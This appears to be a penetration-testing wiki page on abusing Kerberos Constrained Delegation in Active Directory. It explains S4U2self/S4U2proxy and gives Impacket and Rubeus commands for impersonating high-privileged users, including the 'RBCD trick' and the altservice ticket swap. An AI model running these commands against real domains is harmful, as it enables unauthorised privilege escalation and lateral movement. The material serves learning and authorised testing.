---
title: Constrained Delegation (KCD)
description: The delegating service is only allowed to request service tickets to SPNs the domain explicitly allows it to.
categories: [Active Directory]
tags: [Active Directory, Privilege Escalation, Lateral Movement, Kerberos, Kerberos Delegation]
weight: 2
---

## Theory
In **Constrained Delegation (KCD)**, the resources a service principal is allowed to delegate to is explicitly defined in the service account's `msDS-AllowedToDelegateTo` attribute. This approach is considerable more secure comparing to Unconstrained Delegation, where the service account may access any resources on behalf of the user.

### Protocol Transition
Constrained Delegation may be configured with or without protocol transition. The Protocol transition option enables the service to request service tickets for users who authenticates to it via protocols other than Kerberos. However, the responsibility of initial authentication of users in this case is delegated to the service principal.

The process for a Constrained Delegation with protocol transition goes as follows:
1. service principal requests S4U2self on behalf of a user, receiving a service ticket marked **forwardable**
2. service principal requests S4U2proxy to the target service, submitting the forwardable service ticket as evidence.
3. service principal submits the service ticket it receives from S4U2proxy to the target service.

If constrained delegation is configured without protocol transition, in theory, the service must receive a **forwardable** service ticket from an authenticated user.

The process for a Constrained Delegation without protocol transition goes as follows:
1. service principal receives a forwardable service ticket from an authenticated user.
2. service principal requests S4U2proxy to the target service, submitting the forwardable service ticket as evidence.
3. service principal submits the service ticket it receives from S4U2proxy to the target service.

## Abuse
The goal of constrained delegation abuse is to access a target service while impersonating another user, often high-privileged. This requires the attacker to control a service principal that has the SPN of the target service principal inside its `msDS-AllowedToDelegateTo` attribute. The abuse process is different based on whether protocol transition is configured, which is reflected in the service principal's `TRUSTED_TO_AUTH_FOR_DELEGATION` attribute.

### With Protocol Transition
If protocol transition is enabled, we can simply request S4U2self as an impersonated user, then forward the resulting ticket in a S4U2proxy request as the impersonated user to the target service. `getST.py` from Impacket automates this process.
```bash
getST.py -spn "$SPN/$TARGET" -impersonate "$IMPERSONATED_USER" -dc-host "$DC_HOST" "$DOMAIN_FQDN"/"$SERVICE":"$PASS"
```

From Windows machines, Rubeus can be used to abuse this constrained delegation setup the same way.
```cmd
.\Rubeus.exe s4u /nowrap /msdsspn:"cifs/target" /impersonateuser:"administrator" /domain:"domain" /user:"user" /password:"password"
```

This will result in a service ticket for the impersonated user the target service principal will recognize. We can pass-the-ticket to authenticate.

### Without Protocol Transition
If protocol transition is not enabled, we have to find alternative ways to satisfy the requirement for the evidence ticket in our S4U2proxy to the target service. It's possible to wait for or coerce authentication to the service in order to extract a service ticket, however doing so requires ability to execute code with high privileges on the service host.

An alternative would be to setup or abuse an existing RBCD for the target host. The S4U2proxy request to our controlled service principal will result in a forwardable service ticket that we can then send once again as evidence ticket in another S4U2proxy request for our constrained delegation abuse.

#### The "RBCD Trick"
We first create a another computer account as the service principal we control. We call this new account the abuse account, the name of which must end with `$`. Take note of the abuse account's password. This step requires the machine account quota of the domain to be greater than 0.
```bash
addcomputer.py -dc-host "$DC_HOST" -computer-name "$ABUSE_ACCNT" \
"$DOMAIN"/"$SERVICE" -hashes :"$NT_HASH"
```
Next, we add the abuse account to the `msDS-AllowedToActOnBehalfOfOtherIdentity` attribute of our controlled service account using `rbcd.py` from Impacket, setting up Resource-Based Constrained Delegation.
```bash
rbcd.py -delegate-from "$ABUSE_ACCNT" -delegate-to "$SERVICE" -dc-host "$DC_HOST" -action write \
"$DOMAIN"/"$SERVICE" -hashes :"$NT_HASH"
```

We abuse the RBCD we just set up by requesting a service ticket for a user we want to impersonate to the controlled service principal with the identity of the abuse account, using `getST.py` from Impacket.
```bash
getST.py -spn "$SERVICE_SPN" -impersonate "$IMPERSONATED" -dc-host "$DC_HOST" \
"$DOMAIN"/"$ABUSE_ACCNT":"$PASS"
```

Now, we select the `.ccache` file generated from the previous request as additional ticket, and submit it in a S4U2proxy request as the controlled service principal. This will give us a forwardable service ticket to the target SPN.
```bash
getST.py -additional-ticket "$CCACHE_FILE" -impersonate "$IMPERSONATED" -spn "$TARGET_SPN" \
-dc-host "$DC_HOST" "$DOMAIN"/"$SERVICE" -hashes :"$NT_HASH"
```

If the service class portion specified inside `msDS-AllowedToDelegateTo` attribute of our controlled service principal doesn't match the service class we wish to access (e.g. `HTTP` rather than `CIFS` or `HOST`), we can add the `-altservice "$SERVICE_CLASS"` option to the previous command, and the resulting altered service ticket will still be valid. This is because the `sname` attribute of a service ticket, which indicates what service the ticket is allowed to be used for, is unprotected and can thus be altered to access other service classes on the same host.
```bash
getST.py -additional-ticket "$CCACHE_FILE" -impersonate "$IMPERSONATED" -spn "$TARGET_SPN" \
-altservice "$SERVICE_CLASS" -dc-host "$DC_HOST" "$DOMAIN"/"$SERVICE" -hashes :"$NT_HASH"
```

We should now have a service ticket for the impersonated user to the target service. We may use pass-the-ticket to authenticate.

## References
- [Presentation: Delegating Kerberos To Bypass Kerberos Delegation Limitation by Charlie Bromberg](https://www.youtube.com/watch?v=byykEId3FUs)
- [Wagging the Dog: Abusing Resource-Based Constrained Delegation to Attack Active Directory](https://shenaniganslabs.io/2019/01/28/Wagging-the-Dog.html)
